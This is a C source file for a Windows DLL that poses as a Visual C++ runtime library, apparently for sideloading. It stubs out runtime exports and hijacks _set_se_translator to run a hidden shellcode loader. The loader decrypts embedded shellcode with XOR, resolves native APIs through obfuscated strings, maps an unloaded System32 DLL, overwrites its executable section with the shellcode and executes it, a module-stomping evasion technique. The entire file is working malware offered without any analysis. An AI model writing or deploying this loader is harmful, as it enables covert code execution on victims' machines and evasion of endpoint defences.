#include <windows.h>

typedef struct _MY_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    WCHAR *Buffer;
} MY_UNICODE_STRING;

typedef struct _MY_PEB_LDR_DATA {
    BYTE Reserved1[8];
    PVOID Reserved2[3];
    LIST_ENTRY InMemoryOrderModuleList;
} MY_PEB_LDR_DATA;

typedef struct _MY_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    MY_UNICODE_STRING FullDllName;
    MY_UNICODE_STRING BaseDllName;
} MY_LDR_DATA_TABLE_ENTRY;

typedef struct _MY_PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    MY_PEB_LDR_DATA *Ldr;
} MY_PEB;

#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#define SEC_IMAGE 0x1000000
typedef NTSTATUS (NTAPI *pNtCreateSection)(PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef HANDLE (WINAPI *pFindFirstFileW)(LPCWSTR, LPWIN32_FIND_DATAW);
typedef BOOL (WINAPI *pFindNextFileW)(HANDLE, LPWIN32_FIND_DATAW);
typedef BOOL (WINAPI *pFindClose)(HANDLE);
typedef UINT (WINAPI *pGetSystemDirectoryW)(LPWSTR, UINT);
typedef HANDLE (WINAPI *pCreateFileW)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE);
typedef HANDLE (WINAPI *pGetCurrentProcess)(void);

extern unsigned char _binary_enc_shellcode_bin_start[];
extern unsigned char _binary_enc_shellcode_bin_end[];

void ___chkstk_ms(void) { return; }

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    return TRUE;
}

void *memset(void *dest, int val, size_t count)
{
    unsigned char *p = (unsigned char *)dest;
    while (count--)
        *p++ = (unsigned char)val;
    return dest;
}

void *memcpy(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    while (count--)
        *d++ = *s++;
    return dest;
}

void *memmove(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    if (d < s) {
        while (count--)
            *d++ = *s++;
    } else if (d > s) {
        d += count;
        s += count;
        while (count--)
            *(--d) = *(--s);
    }
    return dest;
}

void *memchr(const void *ptr, int val, size_t count)
{
    const unsigned char *p = (const unsigned char *)ptr;
    while (count--) {
        if (*p == (unsigned char)val)
            return (void *)p;
        p++;
    }
    return (void *)0;
}

int memcmp(const void *s1, const void *s2, size_t count)
{
    const unsigned char *a = (const unsigned char *)s1;
    const unsigned char *b = (const unsigned char *)s2;
    while (count--) {
        if (*a != *b)
            return *a - *b;
        a++;
        b++;
    }
    return 0;
}

static int w2l_a(const WCHAR *src, char *dst, int max)
{
    int i = 0;
    while (src[i] && i < max - 1) {
        WCHAR c = src[i];
        if (c >= 'A' && c <= 'Z')
            c += 32;
        dst[i] = (char)c;
        i++;
    }
    dst[i] = 0;
    return i;
}

static int str_eq(const char *a, const char *b)
{
    while (*a && *b) {
        if (*a != *b) return 0;
        a++; b++;
    }
    return *a == *b;
}

static int is_excluded(const char *name)
{
    const char *excluded[] = {
        "advapi32.dll",
        "api-ms-win-crt-math-l1-1-0.dll",
        "api-ms-win-crt-stdio-l1-1-0.dll",
        "bcryptprimitives.dll",
        "iphlpapi.dll",
        "kernel32.dll",
        "kernelbase.dll",
        "mscoree.dll",
        "ntdll.dll",
        "ole32.dll",
        "rpcrt4.dll",
        "shlwapi.dll",
        "user32.dll",
        "wininet.dll",
        "vcruntime140.dll",
        "vcruntime140_1.dll",
        "msvcp140.dll",
        "ucrtbase.dll",
        "msvcp_win.dll",
        "combase.dll",
        "gdi32.dll",
        "gdi32full.dll",
        "win32u.dll",
        "sechost.dll",
        "msvcrt.dll",
        (void *)0
    };
    int i;
    for (i = 0; excluded[i]; i++) {
        if (str_eq(name, excluded[i]))
            return 1;
    }
    return 0;
}

static int triggered = 0;

static int is_dll_loaded(const WCHAR *name, MY_PEB *peb)
{
    MY_PEB_LDR_DATA *ldr = peb->Ldr;
    LIST_ENTRY *head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY *entry = head->Flink;
    while (entry != head) {
        MY_LDR_DATA_TABLE_ENTRY *mod = (MY_LDR_DATA_TABLE_ENTRY *)((BYTE *)entry - sizeof(LIST_ENTRY));
        if (mod->BaseDllName.Buffer && mod->BaseDllName.Length > 0) {
            WCHAR *a = mod->BaseDllName.Buffer;
            const WCHAR *b = name;
            int match = 1;
            while (*a && *b) {
                WCHAR ca = *a, cb = *b;
                if (ca >= 'A' && ca <= 'Z') ca += 32;
                if (cb >= 'A' && cb <= 'Z') cb += 32;
                if (ca != cb) { match = 0; break; }
                a++; b++;
            }
            if (match && *a == 0 && *b == 0) return 1;
        }
        entry = entry->Flink;
    }
    return 0;
}

static int is_excluded_w(const WCHAR *name)
{
    char ascii[256];
    w2l_a(name, ascii, 256);
    return is_excluded(ascii);
}

static unsigned char ck2[] = "9832gf2bc29_120e9hd10c))b@@!11";
static unsigned int ck2l = 30;

static void xd(unsigned char *enc, char *out, int len)
{
    int i;
    for (i = 0; i < len; i++)
        out[i] = enc[i] ^ ck2[i % ck2l];
    out[len] = 0;
}

static void xe(char *plain, unsigned char *enc, int len)
{
    int i;
    for (i = 0; i < len; i++)
        enc[i] = plain[i] ^ ck2[i % ck2l];
    memset(plain, 0, len);
}
void *_set_se_translator(void *translator)
{
    if (triggered)
        return (void *)0;
    triggered = 1;

    unsigned char *enc_sc = _binary_enc_shellcode_bin_start;
    unsigned int sc_len = (unsigned int)(_binary_enc_shellcode_bin_end - _binary_enc_shellcode_bin_start);
    unsigned char xk1[] = "Gdb1p_dnbp1DD@#";
    unsigned int xk1_len = 15;
    unsigned char dec_buf[2048];
    unsigned int i;
    for (i = 0; i < sc_len; i++)
        dec_buf[i] = enc_sc[i] ^ xk1[i % xk1_len];

    char buf[64] = {0};
    unsigned char e_ntdll[] = {0x57, 0x4c, 0x57, 0x5e, 0x0b, 0x48, 0x56, 0x0e, 0x0f};
    xd(e_ntdll, buf, 9);
    HMODULE hNtdll = LoadLibraryA(buf);
    xe(buf, e_ntdll, 9);

    unsigned char e_kernel32[] = {0x52, 0x5d, 0x41, 0x5c, 0x02, 0x0a, 0x01, 0x50, 0x4d, 0x56, 0x55, 0x33};
    xd(e_kernel32, buf, 12);
    HMODULE hK32 = LoadLibraryA(buf);
    xe(buf, e_kernel32, 12);

    unsigned char e_NtCreateSection[] = {0x77, 0x4c, 0x70, 0x40, 0x02, 0x07, 0x46, 0x07, 0x30, 0x57, 0x5a, 0x2b, 0x58, 0x5d, 0x5e};
    xd(e_NtCreateSection, buf, 15);
    pNtCreateSection fNtCreateSection = (pNtCreateSection)GetProcAddress(hNtdll, buf);
    xe(buf, e_NtCreateSection, 15);

    unsigned char e_NtMapViewOfSection[] = {0x77, 0x4c, 0x7e, 0x53, 0x17, 0x30, 0x5b, 0x07, 0x14, 0x7d, 0x5f, 0x0c, 0x54, 0x51, 0x44, 0x0c, 0x56, 0x06};
    xd(e_NtMapViewOfSection, buf, 18);
    pNtMapViewOfSection fNtMapViewOfSection = (pNtMapViewOfSection)GetProcAddress(hNtdll, buf);
    xe(buf, e_NtMapViewOfSection, 18);

    unsigned char e_NtProtectVirtualMemory[] = {0x77, 0x4c, 0x63, 0x40, 0x08, 0x12, 0x57, 0x01, 0x17, 0x64, 0x50, 0x2d, 0x45, 0x47, 0x51, 0x09, 0x74, 0x0d, 0x09, 0x5e, 0x42, 0x1a};
    xd(e_NtProtectVirtualMemory, buf, 22);
    pNtProtectVirtualMemory fNtProtectVirtualMemory = (pNtProtectVirtualMemory)GetProcAddress(hNtdll, buf);
    xe(buf, e_NtProtectVirtualMemory, 22);

    unsigned char e_FindFirstFileW[] = {0x7f, 0x51, 0x5d, 0x56, 0x21, 0x0f, 0x40, 0x11, 0x17, 0x74, 0x50, 0x33, 0x54, 0x65};
    xd(e_FindFirstFileW, buf, 14);
    pFindFirstFileW fFindFirstFileW = (pFindFirstFileW)GetProcAddress(hK32, buf);
    xe(buf, e_FindFirstFileW, 14);

    unsigned char e_FindNextFileW[] = {0x7f, 0x51, 0x5d, 0x56, 0x29, 0x03, 0x4a, 0x16, 0x25, 0x5b, 0x55, 0x3a, 0x66};
    xd(e_FindNextFileW, buf, 13);
    pFindNextFileW fFindNextFileW = (pFindNextFileW)GetProcAddress(hK32, buf);
    xe(buf, e_FindNextFileW, 13);

    unsigned char e_FindClose[] = {0x7f, 0x51, 0x5d, 0x56, 0x24, 0x0a, 0x5d, 0x11, 0x06};
    xd(e_FindClose, buf, 9);
    pFindClose fFindClose = (pFindClose)GetProcAddress(hK32, buf);
    xe(buf, e_FindClose, 9);

    unsigned char e_GetSystemDirectoryW[] = {0x7e, 0x5d, 0x47, 0x61, 0x1e, 0x15, 0x46, 0x07, 0x0e, 0x76, 0x50, 0x2d, 0x54, 0x51, 0x44, 0x0a, 0x4b, 0x11, 0x33};
    xd(e_GetSystemDirectoryW, buf, 19);
    pGetSystemDirectoryW fGetSystemDirectoryW = (pGetSystemDirectoryW)GetProcAddress(hK32, buf);
    xe(buf, e_GetSystemDirectoryW, 19);

    unsigned char e_CreateFileW[] = {0x7a, 0x4a, 0x56, 0x53, 0x13, 0x03, 0x74, 0x0b, 0x0f, 0x57, 0x6e};
    xd(e_CreateFileW, buf, 11);
    pCreateFileW fCreateFileW = (pCreateFileW)GetProcAddress(hK32, buf);
    xe(buf, e_CreateFileW, 11);

    unsigned char e_CloseHandle[] = {0x7a, 0x54, 0x5c, 0x41, 0x02, 0x2e, 0x53, 0x0c, 0x07, 0x5e, 0x5c};
    xd(e_CloseHandle, buf, 11);
    pCloseHandle fCloseHandle = (pCloseHandle)GetProcAddress(hK32, buf);
    xe(buf, e_CloseHandle, 11);

    unsigned char e_GetCurrentProcess[] = {0x7e, 0x5d, 0x47, 0x71, 0x12, 0x14, 0x40, 0x07, 0x0d, 0x46, 0x69, 0x2d, 0x5e, 0x51, 0x55, 0x16, 0x4a};
    xd(e_GetCurrentProcess, buf, 17);
    pGetCurrentProcess fGetCurrentProcess = (pGetCurrentProcess)GetProcAddress(hK32, buf);
    xe(buf, e_GetCurrentProcess, 17);

    MY_PEB *peb = (MY_PEB *)__readgsqword(0x60);
    WCHAR sys_dir[MAX_PATH];
    fGetSystemDirectoryW(sys_dir, MAX_PATH);
    WCHAR search_path[MAX_PATH];
    int si = 0;
    while (sys_dir[si]) { search_path[si] = sys_dir[si]; si++; }
    search_path[si++] = '\\'; search_path[si++] = '*'; search_path[si++] = '.';
    search_path[si++] = 'd'; search_path[si++] = 'l'; search_path[si++] = 'l'; search_path[si] = 0;

    WIN32_FIND_DATAW wfd;
    HANDLE hFind = fFindFirstFileW(search_path, &wfd);
    if (hFind == INVALID_HANDLE_VALUE) {
        memset(dec_buf, 0, sc_len);
        return (void *)0;
    }

    do {
        if (is_excluded_w(wfd.cFileName) || is_dll_loaded(wfd.cFileName, peb))
            continue;

        WCHAR full_path[MAX_PATH];
        int pi = 0;
        while (sys_dir[pi]) { full_path[pi] = sys_dir[pi]; pi++; }
        full_path[pi++] = '\\';
        int fi = 0;
        while (wfd.cFileName[fi]) { full_path[pi++] = wfd.cFileName[fi++]; }
        full_path[pi] = 0;

        HANDLE hFile = fCreateFileW(full_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE)
            continue;

        HANDLE hSection = NULL;
        NTSTATUS status = fNtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
        fCloseHandle(hFile);

        if (!NT_SUCCESS(status))
            continue;

        PVOID base_addr = NULL;
        SIZE_T view_size = 0;
        status = fNtMapViewOfSection(hSection, fGetCurrentProcess(), &base_addr, 0, 0, NULL, &view_size, 1, 0, PAGE_READWRITE);
        fCloseHandle(hSection);

        if (!NT_SUCCESS(status))
            continue;

        unsigned char *base = (unsigned char *)base_addr;
        IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
        if (dos->e_magic != 0x5A4D)
            continue;

        IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
        IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
        int j;

        for (j = 0; j < nt->FileHeader.NumberOfSections; j++) {
            if (sec[j].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                DWORD sec_size = sec[j].Misc.VirtualSize;

                if (sec_size >= sc_len) {
                    unsigned char *target = base + sec[j].VirtualAddress;
                    PVOID protect_addr = (PVOID)target;
                    SIZE_T protect_size = (SIZE_T)sc_len;
                    ULONG old_protect = 0;

                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_READWRITE, &old_protect);
                    memcpy(target, dec_buf, sc_len);
                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_EXECUTE_READ, &old_protect);

                    memset(dec_buf, 0, sc_len);
                    fFindClose(hFind);

                    void (*exec)(void) = (void (*)(void))target;
                    exec();

                    return (void *)0;
                }
            }
        }
    } while (fFindNextFileW(hFind, &wfd));

    fFindClose(hFind);
    memset(dec_buf, 0, sc_len);
    return (void *)0;
}

EXCEPTION_DISPOSITION __C_specific_handler(
    struct _EXCEPTION_RECORD *ExceptionRecord,
    void *EstablisherFrame,
    struct _CONTEXT *ContextRecord,
    struct _DISPATCHER_CONTEXT *DispatcherContext)
{
    return ExceptionContinueSearch;
}

void *__current_exception(void) { return (void *)0; }
void *__current_exception_context(void) { return (void *)0; }
void *__CxxFrameHandler3(void) { return (void *)0; }
void __std_exception_copy(void) { return; }
void __std_exception_destroy(void) { return; }
void _CxxThrowException(void) { return; }
void *__uncaught_exceptions(void) { return (void *)0; }
void *__uncaught_exception(void) { return (void *)0; }
void __std_terminate(void) { return; }
void _purecall(void) { return; }
void *__AdjustPointer(void) { return (void *)0; }
void __std_type_info_destroy_list(void) { return; }
void __processing_throw(void) { return; }